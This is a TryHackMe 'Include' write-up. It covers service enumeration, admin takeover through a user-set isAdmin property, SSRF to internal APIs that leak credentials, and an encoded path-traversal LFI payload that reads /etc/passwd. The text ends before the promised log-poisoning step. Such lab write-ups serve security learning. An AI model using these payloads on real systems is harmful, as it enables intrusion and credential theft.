---
title: "Include"
ctf: "TryHackMe"
category: "machine"
date: "2026-11-30"
description: "A web attack chain involving unsafe profile updates, SSRF, internal API credential disclosure, local file inclusion, and SMTP log poisoning."
tags: ["Web", "SSRF", "LFI", "Log Poisoning", "RCE"]
---

> Flag values, recovered passwords, API secrets, and session cookies are redacted. Base64 responses containing secrets are also redacted. The `guest/guest` login is the starting credential displayed by the lab itself.

Include took me through two web applications and a mail service. I started as a guest in the Review App, changed a profile property to gain admin access, and used the banner-image feature to reach internal APIs. Those APIs exposed credentials for the System Monitoring Portal, where I found the first flag and a file-inclusion parameter.

From there, I used SMTP to get PHP into the mail log, included that log through the vulnerable endpoint, and passed commands to the injected code. That led to the final flag.

## 1. Initial enumeration

### Open services

The Nmap results showed eight open TCP ports:

| Port | Service | Finding |
| --- | --- | --- |
| 22 | SSH | OpenSSH 8.2p1 on Ubuntu |
| 25 | SMTP | Postfix; advertised `mail.filepath.lab` |
| 110 | POP3 | Dovecot |
| 143 | IMAP | Dovecot on Ubuntu |
| 993 | IMAP over TLS | Dovecot |
| 995 | POP3 over TLS | Dovecot |
| 4000 | HTTP | Node.js/Express; page title `Sign In` |
| 50000 | HTTP | Apache 2.4.41; page title `System Monitoring Portal` |

The mail services presented the same certificate, and the scan reported that the PHP session cookie on port 50000 lacked the `HttpOnly` flag. I kept those observations, although cookie theft was not part of the route I used here.

The captures contain different target IP addresses. The commands below retain the addresses recorded during the solve.

<details>
<summary>Full recorded Nmap output</summary>

```text
PORT      STATE SERVICE  REASON         VERSION
22/tcp    open  ssh      syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 ac:36:8c:13:e2:77:ab:da:b5:22:6f:4d:27:2a:55:43 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDQy2ikRNjm3v6fgsWIxOu1N5ZMbnV3xmyoAqz0vPkTJEUMFa0R3tQXii22JMqDefpl0NnWZIwpyOOUgw1WmfzoW+NW9EhYCFuyfiNyaE//hkokNNlZdA6ZqosNzPFxedvwhtg/ENBxg8JdvaU7USvKvVrSW/KlFq1tIKobu4JglHxcFrpkAc5iFIwm1gOuGrXy0E5BQ8pJOPzAkuwIN0EsJ4+eEXAjAf0ez4tkBsl3kIWPZAQFaFMqDhmOfGJgDDpEw3jp9n/DjBoeOMBRKX2oKj2onCcx/r6aq0ajAM/CBD7KAf73bA9SnptGubBBqN9ggJuyByuQqOonk0KjLroXztDHgrVan5XixRZ81CUfLvoKMCgmDAnQDjOpGxY8+Zw6NwPt07cEmXTEIi86+dCsIpftrizjoNIVLrOX+bJkWgL53zhvIBlVJjlLL2BpLXA/v0sogguU2d1nnXEEDCu4YZXMLhVwACrbtFJyKQ6VFcPrSz9igiqdYW6Ka3pxdx0=
|   256 28:6c:bb:2b:14:c2:05:b1:14:75:d1:12:3a:1a:aa:55 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBCYjxGxiE+BaS1QNBhQ7JZbrLIZtjw9Ii/A1Ay5lhgN367cvucUiEweuKv2GInmbght6glbYwggkX2EBkvgVBGk=
|   256 df:55:dc:40:29:24:68:07:3f:2c:93:65:c1:c6:ba:f7 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILXtvChMyaPIbUAFIn8WWkLx9/27IIM5nsz6OtJbl+y6

25/tcp    open  smtp     syn-ack ttl 62 Postfix smtpd
|_smtp-commands: mail.filepath.lab, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8, CHUNKING
| ssl-cert: Subject: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Subject Alternative Name: DNS:ip-10-10-31-82.eu-west-1.compute.internal
| Issuer: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2021-11-10T16:53:34
| Not valid after:  2031-11-08T16:53:34
| MD5:     05c8 4559 9811 a54f 9c53 b3ee f6ad f0fd
| SHA-1:   a24d 7a7f 9ac1 8045 5c5f 5b7c 721a 4e21 0599 ed7c
| SHA-256: 3b59 9d8c f354 edd5 b038 ab62 78a5 643f f059 9d57 e493 a662 5acb 8f6a a181 9956
| -----BEGIN CERTIFICATE-----
| MIIDOTCCAiGgAwIBAgIUZOpVp2fjesLBhoJHfQXOvrRFh2AwDQYJKoZIhvcNAQEL
| BQAwNDEyMDAGA1UEAwwpaXAtMTAtMTAtMzEtODIuZXUtd2VzdC0xLmNvbXB1dGUu
| aW50ZXJuYWwwHhcNMjExMTEwMTY1MzM0WhcNMzExMTA4MTY1MzM0WjA0MTIwMAYD
| VQQDDClpcC0xMC0xMC0zMS04Mi5ldS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDCC
| ASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANCGzRe8Ucyrg1ICrmylNf/G
| Dhe8gGUJsnSdBBwzEhofznOXvjGJ/P+5/ScXSNm5Bb632xtPcZ3wSq9xHq8JqZMu
| oXjoyd4U6VK6aV4xjxlwdE33DgsAHXORv9PkMi+NeYDFsJrdRznSV64mc9xhIqSk
| WdnALkBXvNZcTwy6feITP3F4YTGa5ewRNJSVutU4hBY1CfroZxRnff6kkbF0iqQc
| dSHPjK3NeAZnp4iVID8rBuV/fjjOtZ53z1u6cXmQVc2fljvD4GN3TxV4MKbazqOb
| +kEYdT5MiBEIJjQddhagbMWDYPF7McDSS/I3y4KdL1mI40Fjr6sXKOetrFvRZ+cC
| AwEAAaNDMEEwCQYDVR0TBAIwADA0BgNVHREELTArgilpcC0xMC0xMC0zMS04Mi5l
| dS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDANBgkqhkiG9w0BAQsFAAOCAQEArHg4
| zvCqUMzbSvusDU3d4cPDYnh7a7fAdOeVxHWo8/z/gzB8/ojJ8oYtfDV3qdKRhg0m
| pGSG3A2MZvl9u4FYj2tI8sne5HNTGRNg+3DLR/O9lFR90TH4v4piyAJrc29nFmpe
| Mq8I+JOizeSVG9qMSp6s0hDcHGAs111avS5TkEUvL0GybJIIQabOMDJ1e+Mptca+
| iV+Z+rdfirNzw87twkMxEpwTVPf3h5G0EKwE62Ih8cG1Pk/NrZCz5lN5P2b2BwHQ
| wbmbTgiA+hBmWajlHVu7EwEIsnMGrzTgSacVhHd7WsThLlMQwgNIowzUMagIA0yD
| s6SpR/+RIiQzeFiuTw==
|_-----END CERTIFICATE-----

110/tcp   open  pop3     syn-ack ttl 62 Dovecot pop3d
| ssl-cert: Subject: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Subject Alternative Name: DNS:ip-10-10-31-82.eu-west-1.compute.internal
| Issuer: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2021-11-10T16:53:34
| Not valid after:  2031-11-08T16:53:34
| MD5:     05c8 4559 9811 a54f 9c53 b3ee f6ad f0fd
| SHA-1:   a24d 7a7f 9ac1 8045 5c5f 5b7c 721a 4e21 0599 ed7c
| SHA-256: 3b59 9d8c f354 edd5 b038 ab62 78a5 643f f059 9d57 e493 a662 5acb 8f6a a181 9956
| -----BEGIN CERTIFICATE-----
| MIIDOTCCAiGgAwIBAgIUZOpVp2fjesLBhoJHfQXOvrRFh2AwDQYJKoZIhvcNAQEL
| BQAwNDEyMDAGA1UEAwwpaXAtMTAtMTAtMzEtODIuZXUtd2VzdC0xLmNvbXB1dGUu
| aW50ZXJuYWwwHhcNMjExMTEwMTY1MzM0WhcNMzExMTA4MTY1MzM0WjA0MTIwMAYD
| VQQDDClpcC0xMC0xMC0zMS04Mi5ldS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDCC
| ASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANCGzRe8Ucyrg1ICrmylNf/G
| Dhe8gGUJsnSdBBwzEhofznOXvjGJ/P+5/ScXSNm5Bb632xtPcZ3wSq9xHq8JqZMu
| oXjoyd4U6VK6aV4xjxlwdE33DgsAHXORv9PkMi+NeYDFsJrdRznSV64mc9xhIqSk
| WdnALkBXvNZcTwy6feITP3F4YTGa5ewRNJSVutU4hBY1CfroZxRnff6kkbF0iqQc
| dSHPjK3NeAZnp4iVID8rBuV/fjjOtZ53z1u6cXmQVc2fljvD4GN3TxV4MKbazqOb
| +kEYdT5MiBEIJjQddhagbMWDYPF7McDSS/I3y4KdL1mI40Fjr6sXKOetrFvRZ+cC
| AwEAAaNDMEEwCQYDVR0TBAIwADA0BgNVHREELTArgilpcC0xMC0xMC0zMS04Mi5l
| dS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDANBgkqhkiG9w0BAQsFAAOCAQEArHg4
| zvCqUMzbSvusDU3d4cPDYnh7a7fAdOeVxHWo8/z/gzB8/ojJ8oYtfDV3qdKRhg0m
| pGSG3A2MZvl9u4FYj2tI8sne5HNTGRNg+3DLR/O9lFR90TH4v4piyAJrc29nFmpe
| Mq8I+JOizeSVG9qMSp6s0hDcHGAs111avS5TkEUvL0GybJIIQabOMDJ1e+Mptca+
| iV+Z+rdfirNzw87twkMxEpwTVPf3h5G0EKwE62Ih8cG1Pk/NrZCz5lN5P2b2BwHQ
| wbmbTgiA+hBmWajlHVu7EwEIsnMGrzTgSacVhHd7WsThLlMQwgNIowzUMagIA0yD
| s6SpR/+RIiQzeFiuTw==
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
|_pop3-capabilities: STLS CAPA SASL RESP-CODES AUTH-RESP-CODE PIPELINING UIDL TOP

143/tcp   open  imap     syn-ack ttl 62 Dovecot imapd (Ubuntu)
|_imap-capabilities: ENABLE LOGIN-REFERRALS more have listed post-login ID Pre-login STARTTLS OK capabilities SASL-IR IMAP4rev1 LOGINDISABLEDA0001 IDLE LITERAL+
| ssl-cert: Subject: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Subject Alternative Name: DNS:ip-10-10-31-82.eu-west-1.compute.internal
| Issuer: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2021-11-10T16:53:34
| Not valid after:  2031-11-08T16:53:34
| MD5:     05c8 4559 9811 a54f 9c53 b3ee f6ad f0fd
| SHA-1:   a24d 7a7f 9ac1 8045 5c5f 5b7c 721a 4e21 0599 ed7c
| SHA-256: 3b59 9d8c f354 edd5 b038 ab62 78a5 643f f059 9d57 e493 a662 5acb 8f6a a181 9956
| -----BEGIN CERTIFICATE-----
| MIIDOTCCAiGgAwIBAgIUZOpVp2fjesLBhoJHfQXOvrRFh2AwDQYJKoZIhvcNAQEL
| BQAwNDEyMDAGA1UEAwwpaXAtMTAtMTAtMzEtODIuZXUtd2VzdC0xLmNvbXB1dGUu
| aW50ZXJuYWwwHhcNMjExMTEwMTY1MzM0WhcNMzExMTA4MTY1MzM0WjA0MTIwMAYD
| VQQDDClpcC0xMC0xMC0zMS04Mi5ldS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDCC
| ASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANCGzRe8Ucyrg1ICrmylNf/G
| Dhe8gGUJsnSdBBwzEhofznOXvjGJ/P+5/ScXSNm5Bb632xtPcZ3wSq9xHq8JqZMu
| oXjoyd4U6VK6aV4xjxlwdE33DgsAHXORv9PkMi+NeYDFsJrdRznSV64mc9xhIqSk
| WdnALkBXvNZcTwy6feITP3F4YTGa5ewRNJSVutU4hBY1CfroZxRnff6kkbF0iqQc
| dSHPjK3NeAZnp4iVID8rBuV/fjjOtZ53z1u6cXmQVc2fljvD4GN3TxV4MKbazqOb
| +kEYdT5MiBEIJjQddhagbMWDYPF7McDSS/I3y4KdL1mI40Fjr6sXKOetrFvRZ+cC
| AwEAAaNDMEEwCQYDVR0TBAIwADA0BgNVHREELTArgilpcC0xMC0xMC0zMS04Mi5l
| dS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDANBgkqhkiG9w0BAQsFAAOCAQEArHg4
| zvCqUMzbSvusDU3d4cPDYnh7a7fAdOeVxHWo8/z/gzB8/ojJ8oYtfDV3qdKRhg0m
| pGSG3A2MZvl9u4FYj2tI8sne5HNTGRNg+3DLR/O9lFR90TH4v4piyAJrc29nFmpe
| Mq8I+JOizeSVG9qMSp6s0hDcHGAs111avS5TkEUvL0GybJIIQabOMDJ1e+Mptca+
| iV+Z+rdfirNzw87twkMxEpwTVPf3h5G0EKwE62Ih8cG1Pk/NrZCz5lN5P2b2BwHQ
| wbmbTgiA+hBmWajlHVu7EwEIsnMGrzTgSacVhHd7WsThLlMQwgNIowzUMagIA0yD
| s6SpR/+RIiQzeFiuTw==
|_-----END CERTIFICATE-----

993/tcp   open  ssl/imap syn-ack ttl 62 Dovecot imapd (Ubuntu)
| ssl-cert: Subject: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Subject Alternative Name: DNS:ip-10-10-31-82.eu-west-1.compute.internal
| Issuer: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2021-11-10T16:53:34
| Not valid after:  2031-11-08T16:53:34
| MD5:     05c8 4559 9811 a54f 9c53 b3ee f6ad f0fd
| SHA-1:   a24d 7a7f 9ac1 8045 5c5f 5b7c 721a 4e21 0599 ed7c
| SHA-256: 3b59 9d8c f354 edd5 b038 ab62 78a5 643f f059 9d57 e493 a662 5acb 8f6a a181 9956
| -----BEGIN CERTIFICATE-----
| MIIDOTCCAiGgAwIBAgIUZOpVp2fjesLBhoJHfQXOvrRFh2AwDQYJKoZIhvcNAQEL
| BQAwNDEyMDAGA1UEAwwpaXAtMTAtMTAtMzEtODIuZXUtd2VzdC0xLmNvbXB1dGUu
| aW50ZXJuYWwwHhcNMjExMTEwMTY1MzM0WhcNMzExMTA4MTY1MzM0WjA0MTIwMAYD
| VQQDDClpcC0xMC0xMC0zMS04Mi5ldS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDCC
| ASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANCGzRe8Ucyrg1ICrmylNf/G
| Dhe8gGUJsnSdBBwzEhofznOXvjGJ/P+5/ScXSNm5Bb632xtPcZ3wSq9xHq8JqZMu
| oXjoyd4U6VK6aV4xjxlwdE33DgsAHXORv9PkMi+NeYDFsJrdRznSV64mc9xhIqSk
| WdnALkBXvNZcTwy6feITP3F4YTGa5ewRNJSVutU4hBY1CfroZxRnff6kkbF0iqQc
| dSHPjK3NeAZnp4iVID8rBuV/fjjOtZ53z1u6cXmQVc2fljvD4GN3TxV4MKbazqOb
| +kEYdT5MiBEIJjQddhagbMWDYPF7McDSS/I3y4KdL1mI40Fjr6sXKOetrFvRZ+cC
| AwEAAaNDMEEwCQYDVR0TBAIwADA0BgNVHREELTArgilpcC0xMC0xMC0zMS04Mi5l
| dS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDANBgkqhkiG9w0BAQsFAAOCAQEArHg4
| zvCqUMzbSvusDU3d4cPDYnh7a7fAdOeVxHWo8/z/gzB8/ojJ8oYtfDV3qdKRhg0m
| pGSG3A2MZvl9u4FYj2tI8sne5HNTGRNg+3DLR/O9lFR90TH4v4piyAJrc29nFmpe
| Mq8I+JOizeSVG9qMSp6s0hDcHGAs111avS5TkEUvL0GybJIIQabOMDJ1e+Mptca+
| iV+Z+rdfirNzw87twkMxEpwTVPf3h5G0EKwE62Ih8cG1Pk/NrZCz5lN5P2b2BwHQ
| wbmbTgiA+hBmWajlHVu7EwEIsnMGrzTgSacVhHd7WsThLlMQwgNIowzUMagIA0yD
| s6SpR/+RIiQzeFiuTw==
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time

995/tcp   open  ssl/pop3 syn-ack ttl 62 Dovecot pop3d
| ssl-cert: Subject: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Subject Alternative Name: DNS:ip-10-10-31-82.eu-west-1.compute.internal
| Issuer: commonName=ip-10-10-31-82.eu-west-1.compute.internal
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2021-11-10T16:53:34
| Not valid after:  2031-11-08T16:53:34
| MD5:     05c8 4559 9811 a54f 9c53 b3ee f6ad f0fd
| SHA-1:   a24d 7a7f 9ac1 8045 5c5f 5b7c 721a 4e21 0599 ed7c
| SHA-256: 3b59 9d8c f354 edd5 b038 ab62 78a5 643f f059 9d57 e493 a662 5acb 8f6a a181 9956
| -----BEGIN CERTIFICATE-----
| MIIDOTCCAiGgAwIBAgIUZOpVp2fjesLBhoJHfQXOvrRFh2AwDQYJKoZIhvcNAQEL
| BQAwNDEyMDAGA1UEAwwpaXAtMTAtMTAtMzEtODIuZXUtd2VzdC0xLmNvbXB1dGUu
| aW50ZXJuYWwwHhcNMjExMTEwMTY1MzM0WhcNMzExMTA4MTY1MzM0WjA0MTIwMAYD
| VQQDDClpcC0xMC0xMC0zMS04Mi5ldS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDCC
| ASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANCGzRe8Ucyrg1ICrmylNf/G
| Dhe8gGUJsnSdBBwzEhofznOXvjGJ/P+5/ScXSNm5Bb632xtPcZ3wSq9xHq8JqZMu
| oXjoyd4U6VK6aV4xjxlwdE33DgsAHXORv9PkMi+NeYDFsJrdRznSV64mc9xhIqSk
| WdnALkBXvNZcTwy6feITP3F4YTGa5ewRNJSVutU4hBY1CfroZxRnff6kkbF0iqQc
| dSHPjK3NeAZnp4iVID8rBuV/fjjOtZ53z1u6cXmQVc2fljvD4GN3TxV4MKbazqOb
| +kEYdT5MiBEIJjQddhagbMWDYPF7McDSS/I3y4KdL1mI40Fjr6sXKOetrFvRZ+cC
| AwEAAaNDMEEwCQYDVR0TBAIwADA0BgNVHREELTArgilpcC0xMC0xMC0zMS04Mi5l
| dS13ZXN0LTEuY29tcHV0ZS5pbnRlcm5hbDANBgkqhkiG9w0BAQsFAAOCAQEArHg4
| zvCqUMzbSvusDU3d4cPDYnh7a7fAdOeVxHWo8/z/gzB8/ojJ8oYtfDV3qdKRhg0m
| pGSG3A2MZvl9u4FYj2tI8sne5HNTGRNg+3DLR/O9lFR90TH4v4piyAJrc29nFmpe
| Mq8I+JOizeSVG9qMSp6s0hDcHGAs111avS5TkEUvL0GybJIIQabOMDJ1e+Mptca+
| iV+Z+rdfirNzw87twkMxEpwTVPf3h5G0EKwE62Ih8cG1Pk/NrZCz5lN5P2b2BwHQ
| wbmbTgiA+hBmWajlHVu7EwEIsnMGrzTgSacVhHd7WsThLlMQwgNIowzUMagIA0yD
| s6SpR/+RIiQzeFiuTw==
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time

4000/tcp  open  http     syn-ack ttl 62 Node.js (Express middleware)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Sign In

50000/tcp open  http     syn-ack ttl 62 Apache httpd 2.4.41 ((Ubuntu))
|_http-title: System Monitoring Portal
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
```

</details>

### SMTP username enumeration

I also tried SMTP username enumeration using `VRFY`:

```bash
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t 10.48.173.143
```

The result identified `root` and `mysql` as existing users. This did not provide credentials or lead directly to the web applications, but it was part of the initial enumeration.

![SMTP username enumeration identifying root and mysql](<../../assets/writeups/thm-include/Pasted image 20261114225123.png>)

## 2. Review App on port 4000

### Logging in as guest

I found the same login page through `mail.filepath.lab`, `include.thm`, and `filepath.lab` on port 4000. The page explicitly displayed the starting credentials, `guest/guest`.

![Review App login page displaying the lab's guest credentials](<../../assets/writeups/thm-include/Pasted image 20261115003438.png>)

After logging in, I had a guest profile and a list of friends to add.

![Guest dashboard with a profile and available friends](<../../assets/writeups/thm-include/Pasted image 20261115003532.png>)

Opening the profile showed properties laid out like a JavaScript object, including `isAdmin: false`.

![Guest profile showing isAdmin set to false](<../../assets/writeups/thm-include/Pasted image 20261115003706.png>)

### Changing the authorization property

The profile also had a **Recommend an Activity** section with fields for an activity type and an activity name.

![Recommend an Activity form on the guest profile](<../../assets/writeups/thm-include/Pasted image 20261115003848.png>)

I used that form to add `isAdmin` with the value `true`:

| Field | Value I entered |
| --- | --- |
| Activity Type | `isAdmin` |
| Activity Name | `true` |

After submitting it, the profile displayed `isAdmin: "true"`, and the navigation gained **API** and **Settings** tabs.

![Updated isAdmin property and newly available admin tabs](<../../assets/writeups/thm-include/Pasted image 20261115004104.png>)

I initially suspected prototype pollution because of the object-like profile. The action recorded here was directly setting the `isAdmin` property through the form; I did not use a prototype-specific payload. That user-controlled property was enough to unlock the admin features.

### The internal API documentation

The API tab listed two services on the server's loopback address:

- `http://127.0.0.1:5000/internal-api`
- `http://127.0.0.1:5000/getAllAdmins101099991`

The examples showed a secret-key response and a response containing Review App and SysMon account fields.

![Admin API dashboard listing the two loopback endpoints, with the example secret redacted](<../../assets/writeups/thm-include/Pasted image 20261115004159.png>)

## 3. SSRF through the banner-image URL

### Confirming a server-side request

The Settings page allowed an admin to change the banner image by supplying an external URL.

![Admin settings with an editable banner-image URL](<../../assets/writeups/thm-include/Pasted image 20261115005000.png>)

I pointed it at a URL on my own machine:

```text
http://192.168.167.100:4444/ssrf.txt
```

![Banner URL changed to the listener on my machine](<../../assets/writeups/thm-include/Pasted image 20261115005715.png>)

My HTTP server received a request from the target. The file returned 404, but the incoming request confirmed that the application had fetched the supplied URL from the server side.

The listener shown in the screenshot was:

```bash
python -m http.server 4444
```

![Local HTTP server recording the target's request for ssrf.txt](<../../assets/writeups/thm-include/Pasted image 20261115005744.png>)

### Fetching the first internal API

I then used the same URL-fetching feature to request the first API from the documentation. The returned JSON appeared in the banner setting as a Base64 data URL.

![Internal API response displayed as a data URL, with its encoded secret redacted](<../../assets/writeups/thm-include/Pasted image 20261115010315.png>)

I decoded the Base64 portion locally. The encoded value is omitted here because Base64 would still expose the underlying secret.

```bash
echo '<BASE64_RESPONSE_REDACTED>' | base64 -d
```

The decoded response had this structure:

```json
{
  "secretKey": "[REDACTED]",
  "confidentialInfo": "This is very confidential information. Handle with care."
}
```

### Retrieving application credentials

I repeated the process for the second API.

![Second internal API response, with the Base64-encoded credentials redacted](<../../assets/writeups/thm-include/Pasted image 20261115011647.png>)

After decoding that response, I had credentials for two applications:

```json
{
  "ReviewAppUsername": "admin",
  "ReviewAppPassword": "[REDACTED]",
  "SysMonAppUsername": "administrator",
  "SysMonAppPassword": "[REDACTED]"
}
```

| Application | Username | Password |
| --- | --- | --- |
| Review App | `admin` | `[REDACTED]` |
| SysMon | `administrator` | `[REDACTED]` |

The Nmap page title on port 50000 had already identified a System Monitoring Portal. That made it the next place to try the SysMon credentials.

## 4. System Monitoring Portal on port 50000

### Logging in and finding the first flag

At `http://include.thm:50000/login.php`, I found the SysMon login form.

![SysMon login form on port 50000](<../../assets/writeups/thm-include/Pasted image 20261115011928.png>)

I logged in as `administrator` using the password recovered from the internal API. The dashboard displayed the first flag.

![Authenticated SysMon dashboard with the first flag redacted](<../../assets/writeups/thm-include/Pasted image 20261115012212.png>)

### Directory enumeration

I continued by running `dirsearch` against port 50000:

```text
┌──(kali㉿kali)-[~/Desktop/thm]
└─$ dirsearch -u http://include.thm:50000
/usr/lib/python3/dist-packages/dirsearch/dirsearch.py:23: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  from pkg_resources import DistributionNotFound, VersionConflict

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 25 | Wordlist size: 11460

Output File: /home/kali/Desktop/thm/reports/http_include.thm_50000/_26-11-14_15-38-27.txt

Target: http://include.thm:50000/

[15:38:27] Starting:
[15:38:29] 403 -  279B  - /.ht_wsr.txt
[15:38:29] 403 -  279B  - /.htaccess.bak1
[15:38:29] 403 -  279B  - /.htaccess.orig
[15:38:29] 403 -  279B  - /.htaccess.sample
[15:38:29] 403 -  279B  - /.htaccess.save
[15:38:29] 403 -  279B  - /.htaccess_sc
[15:38:29] 403 -  279B  - /.htaccess_extra
[15:38:29] 403 -  279B  - /.htaccessOLD
[15:38:29] 403 -  279B  - /.htaccess_orig
[15:38:29] 403 -  279B  - /.htaccessBAK
[15:38:29] 403 -  279B  - /.htaccessOLD2
[15:38:29] 403 -  279B  - /.htm
[15:38:29] 403 -  279B  - /.html
[15:38:29] 403 -  279B  - /.htpasswd_test
[15:38:29] 403 -  279B  - /.httr-oauth
[15:38:29] 403 -  279B  - /.htpasswds
[15:38:29] 403 -  279B  - /.php
[15:38:35] 500 -    0B  - /api.php
[15:38:35] 200 -    0B  - /auth.php
[15:38:38] 302 -    1KB - /dashboard.php  ->  login.php
[15:38:42] 301 -  324B  - /javascript  ->  http://include.thm:50000/javascript/
[15:38:43] 200 -  824B  - /login.php
[15:38:43] 302 -    0B  - /logout.php  ->  index.php
[15:38:46] 403 -  279B  - /phpmyadmin
[15:38:46] 403 -  279B  - /phpmyadmin/
[15:38:46] 403 -  279B  - /phpmyadmin/ChangeLog
[15:38:46] 403 -  279B  - /phpmyadmin/doc/html/index.html
[15:38:46] 403 -  279B  - /phpmyadmin/docs/html/index.html
[15:38:46] 403 -  279B  - /phpmyadmin/README
[15:38:46] 403 -  279B  - /phpmyadmin/phpmyadmin/index.php
[15:38:46] 403 -  279B  - /phpmyadmin/index.php
[15:38:46] 403 -  279B  - /phpmyadmin/scripts/setup.php
[15:38:47] 302 -    0B  - /profile.php  ->  login.php
[15:38:49] 403 -  279B  - /server-status
[15:38:49] 403 -  279B  - /server-status/
[15:38:51] 200 -  632B  - /templates/
[15:38:51] 301 -  323B  - /templates  ->  http://include.thm:50000/templates/
[15:38:52] 301 -  321B  - /uploads  ->  http://include.thm:50000/uploads/
[15:38:52] 200 -  458B  - /uploads/

Task Completed
```

The two directories I focused on were `/templates/` and `/uploads/`. The templates directory had a listing of CSS, JavaScript, and PHP files, but I did not find the next step there.

![Directory listing under templates](<../../assets/writeups/thm-include/Pasted image 20261115021128.png>)

The uploads directory contained `profile.png`.

![Uploads directory containing profile.png](<../../assets/writeups/thm-include/Pasted image 20261115021230.png>)

### Finding the image-loading parameter

The dashboard's source loaded that image through `profile.php?img=profile.png`.

![Dashboard source showing the img parameter on profile.php](<../../assets/writeups/thm-include/Pasted image 20261115021445.png>)

Opening the endpoint directly displayed the PNG's raw contents in the browser. The `img` parameter was now worth testing for file inclusion.

![Direct request to profile.php returning the profile image's raw contents](<../../assets/writeups/thm-include/Pasted image 20261115021531.png>)

## 5. Local file inclusion

### Reading /etc/passwd

I fuzzed the `img` parameter in Caido using the [SecLists LFI-Jhaddix wordlist](https://github.com/danielmiessler/SecLists/blob/master/Fuzzing/LFI/LFI-Jhaddix.txt).

The working payload was:

```text
....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2F....%2F%2Fetc%2Fpasswd
```

It returned `/etc/passwd`, confirming that I could read a local file through the image-loading endpoint.

![Caido fuzzing results and passwd response, with the session cookie redacted](<../../assets/writeups/thm-include/Pasted image 20261115023732.png>)

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false
uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin
tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
